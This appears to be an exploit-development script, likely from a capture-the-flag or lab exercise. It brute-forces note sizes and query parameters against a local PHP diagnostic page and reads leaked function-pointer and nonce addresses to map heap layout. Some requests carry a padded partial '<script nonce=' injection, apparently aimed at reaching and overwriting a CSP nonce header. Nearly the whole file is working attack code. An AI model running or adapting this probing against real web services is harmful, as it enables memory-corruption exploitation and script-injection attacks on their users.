#!/usr/bin/env python3
import urllib.request, urllib.parse, json, os, sys, string, random, time
BASE='http://127.0.0.1:18080/diag_view.php'
NOTE_DIR='/tmp/folio-notes'
os.makedirs(NOTE_DIR, exist_ok=True)
def make_note(A,M,id='1'*32):
    with open(f'{NOTE_DIR}/{id}.json','w') as f:
        json.dump({'name':'N'*A,'memo':'M'*M,'created_at':1}, f, separators=(',',':'))
    return id
def fetch(id, extras):
    params=[('id',id),('carry','C'*54)]+extras
    try:
        with urllib.request.urlopen(BASE+'?'+urllib.parse.urlencode(params, doseq=True),timeout=2) as r: txt=r.read().decode('latin1')
    except Exception as e: return None
    vals={}
    for line in txt.splitlines():
        p=line.split()
        if len(p)==3: vals[p[0]]=int(p[2],16)
    return vals
# warm
id='1'*32
make_note(112,112,id)
for _ in range(20): fetch(id,[])
As=[0,1,2,4,8,16,24,32,40,48,56,64,72,80,88,96,104,112,120,128,144,160,192,224,248,256,264,280,300,312,320,336,352,384,416,448,480,512,520,600,700,800,900,1000,1100,1200,1300,1400,1500,1560]
Ms=[0,1,8,16,24,32,40,48,56,64,72,80,88,96,104,112,120,128,144,160,192,224,248,255,256,264,280,300,312,320,336,352,384,416,448,480,512,800,1200,1560,2000,2400,3000,3600]
patterns=[[]]
for n in [1,2,4,8,12,16,24,32,48,64,96,128]:
  for sz in [1,2,4,8,16,24,31,32,33,39,40,41,48,56,64,72,80,88,96,104,112,120,128,144,160,192,224,248,255,256,264,280,300,320,384,512,768,1024]:
    patterns.append([(f'g{i}','G'*sz) for i in range(n)])
for pad in range(0,128):
    patterns.append([('g','Q'*pad+"<script nonce='")])
print('patterns',len(patterns)); sys.stdout.flush()
count=0; best=[]
for A in As:
  for M in Ms:
    make_note(A,M,id)
    for extras in patterns:
      vals=fetch(id,extras); count+=1
      if not vals or 'fn' not in vals: continue
      dist=vals['nonce']-vals['fn']
      # target nonce header at dist-24
      if 0<dist<8000:
        best.append((dist,A,M,len(extras), len(extras[0][1]) if extras else 0, vals))
        print('FNPOS',dist,'A',A,'M',M,'n',len(extras),'sz',len(extras[0][1]) if extras else 0,'fn',hex(vals['fn']),'nonce',hex(vals['nonce'])); sys.stdout.flush()
        if dist-24 <= 3120:
          print('REACHABLE_HEADER',dist,A,M,extras[:2],vals); raise SystemExit
      if count%10000==0:
        print('progress',count,'best',[(b[0],b[1],b[2],b[3],b[4]) for b in sorted(best)[:5]]); sys.stdout.flush()
print('done',count,'best count',len(best))
for b in sorted(best)[:50]: print(b[:5])
